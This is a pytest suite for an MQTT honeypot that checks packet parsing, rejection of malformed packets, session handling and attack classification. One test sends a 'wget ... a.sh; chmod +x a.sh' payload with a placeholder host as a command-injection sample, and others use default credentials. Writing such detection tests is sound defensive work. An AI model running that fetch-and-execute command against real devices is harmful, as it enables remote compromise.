"""MQTT honeypot protocol tests: raw sockets, so every byte is explicit."""
import struct
import time

import pytest

from backend.config import Settings
from backend.core.detection import History, evaluate
from tests.firmware.conftest import MQTT_PORT, Conn, Honeypot


def classify(ev):
    d = evaluate(ev, History(), Settings())
    return d.attack_type, d.risk_score


def s16(b):
    if isinstance(b, str):
        b = b.encode()
    return struct.pack(">H", len(b)) + b


def varint(n):
    out = b""
    while True:
        d = n % 128
        n //= 128
        out += bytes([d | (0x80 if n else 0)])
        if not n:
            return out


def pkt(header, body=b""):
    return bytes([header]) + varint(len(body)) + body


def connect(client_id="dev1", user=None, password=None, level=4, name="MQTT",
            clean=True, keepalive=60, flags=None, will=None, props=False,
            extra=b""):
    f = (0x02 if clean else 0)
    if will:
        f |= 0x04
    if user is not None:
        f |= 0x80
    if password is not None:
        f |= 0x40
    if flags is not None:
        f = flags
    body = s16(name) + bytes([level, f]) + struct.pack(">H", keepalive)
    if props:
        body += b"\x05\x11\x00\x00\x00\x0a"         # session expiry property
    body += s16(client_id)
    if will:
        if props:
            body += b"\x00"
        body += s16(will[0]) + s16(will[1])
    if user is not None:
        body += s16(user)
    if password is not None:
        body += s16(password)
    return pkt(0x10, body + extra)


def publish(topic, payload=b"", qos=0, pid=1, dup=False, retain=False):
    h = 0x30 | (0x08 if dup else 0) | (qos << 1) | (1 if retain else 0)
    body = s16(topic) + (struct.pack(">H", pid) if qos else b"") + payload
    return pkt(h, body)


def subscribe(filters, pid=7, header=0x82):
    body = struct.pack(">H", pid)
    for f, q in filters:
        body += s16(f) + bytes([q])
    return pkt(header, body)


def session(hp, **kw):
    c = Conn(MQTT_PORT)
    c.send(connect(**kw))
    assert c.recv(4) == b"\x20\x02\x00\x00", "CONNACK"
    ev = hp.next_event()
    assert ev["method"] == "CONNECT"
    return c, ev


def expect_violation(hp, c, reason, closed=True):
    ev = hp.next_event()
    assert ev["method"] == "MALFORMED" and ev["endpoint"] == "mqtt/violation", ev
    assert ("reason=" + reason) in ev["payload"], ev
    if closed:
        assert c.closed(), "connection should be closed"
    c.close()
    return ev


# ------------------------------------------------------------------ CONNECT

def test_connect_311_without_credentials_is_not_an_attack(hp):
    c, ev = session(hp)
    assert (ev["protocol"], ev["service"]) == ("MQTT", "mqtt")
    assert ev["source_ip"] == "127.0.0.1" and ev["node_id"] == "HOST-TEST-NODE"
    assert ev["event_id"].startswith("777-")
    assert "client_id=dev1" in ev["payload"] and "level=4" in ev["payload"]
    assert "username=" not in ev["payload"] and "password" not in ev["payload"]
    assert classify(ev) == ("unknown", 10)
    c.close()


def test_connect_with_credentials_is_credential_attempt(hp):
    c, ev = session(hp, user="admin", password="admin")
    assert "username=admin&password=admin" in ev["payload"]
    assert classify(ev) == ("credential_attempt", 60)
    c.close()


def test_connect_31_mqisdp_accepted(hp):
    c, ev = session(hp, name="MQIsdp", level=3)
    assert "level=3" in ev["payload"]
    c.close()


def test_connect_with_will_captured(hp):
    c, ev = session(hp, will=("home/status", "offline"))
    assert "will_topic=home/status&will_msg=offline" in ev["payload"]
    c.close()


def test_connect_empty_client_id_rules(hp):
    c, _ = session(hp, client_id="")                     # clean session: allowed
    c.close()
    c = Conn(MQTT_PORT)
    c.send(connect(client_id="", clean=False))
    assert c.recv(4) == b"\x20\x02\x00\x02"              # identifier rejected
    assert "result=refused_client_id" in hp.next_event()["payload"]
    assert c.closed()


def test_mqtt5_refused_with_v5_connack_but_identity_captured(hp):
    c = Conn(MQTT_PORT)
    c.send(connect(level=5, props=True, user="root", password="toor",
                   will=("w", "x")))
    assert c.recv(5) == b"\x20\x03\x00\x84\x00"          # v5: unsupported version
    ev = hp.next_event()
    assert "result=refused_mqtt5_unsupported" in ev["payload"]
    assert "username=root&password=toor" in ev["payload"]
    assert c.closed()


def test_unsupported_level_gets_connack_code_1(hp):
    c = Conn(MQTT_PORT)
    c.send(connect(level=6))
    assert c.recv(4) == b"\x20\x02\x00\x01"
    expect_violation(hp, c, "connect_protocol_level")


@pytest.mark.parametrize("packet,reason", [
    (connect(name="HTTP"), "connect_protocol_name"),
    (connect(flags=0x03), "connect_flags"),              # reserved bit
    (connect(password="x"), "connect_flags"),            # password, no username
    (connect(flags=0x0a), "connect_flags"),              # will QoS, no will
    (connect(flags=0x1e), "connect_flags"),              # will QoS 3
    (connect(extra=b"zz"), "connect_payload"),           # trailing bytes
    (connect(client_id=b"\xc0\xaf"), "connect_payload"), # overlong UTF-8
    (connect(client_id=b"a\x00b"), "connect_payload"),   # embedded NUL
    (b"\x11" + connect()[1:], "connect_header"),         # fixed-header flags
])
def test_invalid_connect_rejected(hp, packet, reason):
    c = Conn(MQTT_PORT)
    c.send(packet)
    expect_violation(hp, c, reason)


# ------------------------------------------------------------------ PUBLISH

def test_publish_qos0_reported_and_not_acked(hp):
    c, _ = session(hp)
    c.send(publish("home/door/cmd", b"unlock"))
    ev = hp.next_event()
    assert ev["method"] == "PUBLISH" and ev["endpoint"] == "home/door/cmd"
    assert ev["payload"] == "qos=0&retain=0&len=6&data=unlock"
    assert classify(ev) == ("unknown", 10)
    c.send(b"\xc0\x00")
    assert c.recv(2) == b"\xd0\x00", "only PINGRESP expected on the wire"
    c.close()


def test_publish_qos1_puback(hp):
    c, _ = session(hp)
    c.send(publish("t", b"x", qos=1, pid=0x1234))
    assert c.recv(4) == b"\x40\x02\x12\x34"
    assert hp.next_event()["payload"].startswith("qos=1")
    c.close()


def test_publish_qos2_full_handshake(hp):
    c, _ = session(hp)
    c.send(publish("t", b"x", qos=2, pid=9, dup=True, retain=True))
    assert c.recv(4) == b"\x50\x02\x00\x09"              # PUBREC
    assert hp.next_event()["payload"].startswith("qos=2&retain=1")
    c.send(b"\x62\x02\x00\x09")                          # PUBREL
    assert c.recv(4) == b"\x70\x02\x00\x09"              # PUBCOMP
    c.close()


def test_publish_command_injection_payload_classified(hp):
    c, _ = session(hp)
    c.send(publish("cmd", b"wget http://x/a.sh; chmod +x a.sh"))
    assert classify(hp.next_event()) == ("command_injection_attempt", 90)
    c.close()


def test_publish_binary_payload_becomes_valid_ascii_json(hp):
    c, _ = session(hp)
    c.send(publish("bin", b'\x00\xff"\\\n' + b"A" * 400))
    ev = hp.next_event()
    assert '\\x00\\xff"\\x5c\\x0a' in ev["payload"]
    assert ev["payload"].endswith("...") and "len=405" in ev["payload"]
    ev["payload"].encode("ascii")
    c.close()


@pytest.mark.parametrize("packet,reason", [
    (pkt(0x36, s16("t") + b"\x00\x01"), "publish_flags"),         # QoS 3
    (publish("t", b"x", dup=True), "publish_flags"),              # QoS 0 + DUP
    (publish("a/#", b"x"), "publish_topic"),                      # wildcard
    (publish("a/+/b", b"x"), "publish_topic"),
    (publish(b"a\xed\xa0\x80", b"x"), "publish_topic"),           # surrogate
    (publish("", b"x"), "publish_topic"),                         # empty
    (publish("t", b"x", qos=1, pid=0), "publish_packet_id"),
    (pkt(0x32, s16("t")), "publish_packet_id"),                   # id missing
])
def test_invalid_publish_rejected(hp, packet, reason):
    c, _ = session(hp)
    c.send(packet)
    expect_violation(hp, c, reason)


# ---------------------------------------------------------------- SUBSCRIBE

def test_subscribe_suback_grants_requested_qos(hp):
    c, _ = session(hp)
    c.send(subscribe([("#", 0), ("home/+/temp", 1), ("$SYS/#", 2)]))
    assert c.recv(7) == b"\x90\x05\x00\x07\x00\x01\x02"
    ev = hp.next_event()
    assert ev["method"] == "SUBSCRIBE" and ev["endpoint"] == "#"
    assert ev["payload"] == "filters=#,home/+/temp,$SYS/#"
    assert classify(ev) == ("mqtt_wildcard_subscription", 55)
    c.close()


@pytest.mark.parametrize("packet,reason", [
    (subscribe([("a", 0)], header=0x80), "subscription_header"),  # flags
    (subscribe([("a", 0)], pid=0), "subscription_header"),
    (pkt(0x82, b"\x00\x01"), "subscription_header"),              # no filters
    (subscribe([("a", 0x04)]), "subscribe_options"),              # v5 No Local
    (subscribe([("a", 3)]), "subscribe_options"),                 # QoS 3
    (subscribe([("a/#/b", 0)]), "subscription_filter"),
    (subscribe([("a+", 0)]), "subscription_filter"),
    (subscribe([("a/b#", 0)]), "subscription_filter"),
    (subscribe([("+a/b", 0)]), "subscription_filter"),
    (subscribe([("", 0)]), "subscription_filter"),
    (subscribe([(f"t/{i}", 0) for i in range(17)]), "subscription_filter"),
])
def test_invalid_subscribe_rejected(hp, packet, reason):
    c, _ = session(hp)
    c.send(packet)
    expect_violation(hp, c, reason)


def test_unsubscribe_unsuback(hp):
    c, _ = session(hp)
    c.send(pkt(0xa2, b"\x00\x05" + s16("a/b")))
    assert c.recv(4) == b"\xb0\x02\x00\x05"
    c.close()


# ----------------------------------------------------- session and framing

def test_disconnect_closes_and_summary_is_reported(hp):
    c, _ = session(hp)
    c.send(publish("t", b"x", qos=1, pid=1))
    c.recv(4)
    hp.next_event()
    c.send(b"\xe0\x00")
    assert c.closed()
    ev = hp.next_event(summary=True)
    assert (ev["endpoint"], ev["method"]) == ("mqtt/disconnect", "DISCONNECT")
    assert ev["payload"].startswith("reason=client_disconnect&packets=3&duration_ms=")
    assert classify(ev) == ("unknown", 10)


def test_abrupt_close_reported_as_peer_closed(hp):
    c, _ = session(hp)
    c.close()
    assert hp.next_event(summary=True)["payload"].startswith(
        "reason=peer_closed&packets=1")


def test_idle_session_is_dropped_and_reported(hp):
    c, _ = session(hp, keepalive=0)
    t0 = time.time()
    assert c.closed(timeout=6)
    assert time.time() - t0 < 4
    assert hp.next_event(summary=True)["payload"].startswith("reason=idle_timeout")


def test_second_connect_rejected(hp):
    c, _ = session(hp)
    c.send(connect())
    expect_violation(hp, c, "second_connect")


def test_server_only_packet_type_rejected(hp):
    c, _ = session(hp)
    c.send(b"\x20\x02\x00\x00")                          # CONNACK from a client
    expect_violation(hp, c, "unexpected_packet_type")
    assert hp.next_event(summary=True)["payload"].startswith(
        "reason=protocol_violation")


def test_first_packet_not_connect_reported_with_sample(hp):
    c = Conn(MQTT_PORT)
    c.send(publish("t", b"x"))
    assert "reason=not_mqtt" in hp.next_event()["payload"]
    assert c.closed()


def test_http_request_on_mqtt_port_reported_with_sample(hp):
    c = Conn(MQTT_PORT)
    c.send(b"GET / HTTP/1.1\r\nHost: x\r\n\r\n")
    ev = hp.next_event()
    assert "reason=not_mqtt&data=GET / HTTP/1.1\\x0d\\x0a" in ev["payload"]
    assert classify(ev) == ("protocol_violation", 30)
    assert c.closed()


def test_silent_connection_reported_as_probe(hp):
    c = Conn(MQTT_PORT)
    ev = hp.next_event(timeout=4)
    assert (ev["endpoint"], ev["method"]) == ("mqtt/connection", "TCP")
    assert classify(ev) == ("connection_probe", 10)
    assert c.closed()


def test_oversized_packet_rejected_without_reading_it(hp):
    c, _ = session(hp)
    c.send(b"\x30" + varint(200000))
    ev = expect_violation(hp, c, "oversized_packet")
    assert "declared_len=200000" in ev["payload"]


def test_five_byte_remaining_length_rejected(hp):
    c, _ = session(hp)
    c.send(b"\x30\xff\xff\xff\xff\x7f")
    expect_violation(hp, c, "remaining_length")


def test_truncated_packet_times_out(hp):
    c, _ = session(hp)
    c.send(b"\x30\x0a\x00\x01t")
    expect_violation(hp, c, "truncated_packet", closed=False)


def test_slow_drip_cannot_hold_the_listener(hp):
    c = Conn(MQTT_PORT)
    c.send(connect()[:6])
    t0 = time.time()
    assert c.closed(timeout=6)
    assert time.time() - t0 < 4
    assert "reason=truncated_packet" in hp.next_event()["payload"]


def test_per_session_event_cap(hp):
    c, _ = session(hp)
    for i in range(14):
        c.send(publish("flood/%d" % i, b"x", qos=1, pid=i + 1))
        assert c.recv(4)[0] == 0x40                      # every one still acked
    time.sleep(0.6)
    assert len(hp.drain()) == 7                          # 8 incl. CONNECT
    c.close()
    assert hp.next_event(summary=True)["payload"].startswith(
        "reason=peer_closed&packets=15")                 # summary is exempt
    c.close()


def test_events_fit_backend_schema(hp):
    c, ev = session(hp, client_id="c" * 300, user="u" * 300, password="p" * 300)
    assert len(ev["payload"]) < 640
    c.send(publish("t" * 300, b"d" * 900))
    ev = hp.next_event()
    assert len(ev["endpoint"]) <= 255 and len(ev["method"]) <= 20
    assert len(ev["payload"]) < 640
    c.close()


def test_still_serving_after_all_of_the_above(hp):
    c, _ = session(hp)
    c.send(b"\xc0\x00")
    assert c.recv(2) == b"\xd0\x00"
    c.close()
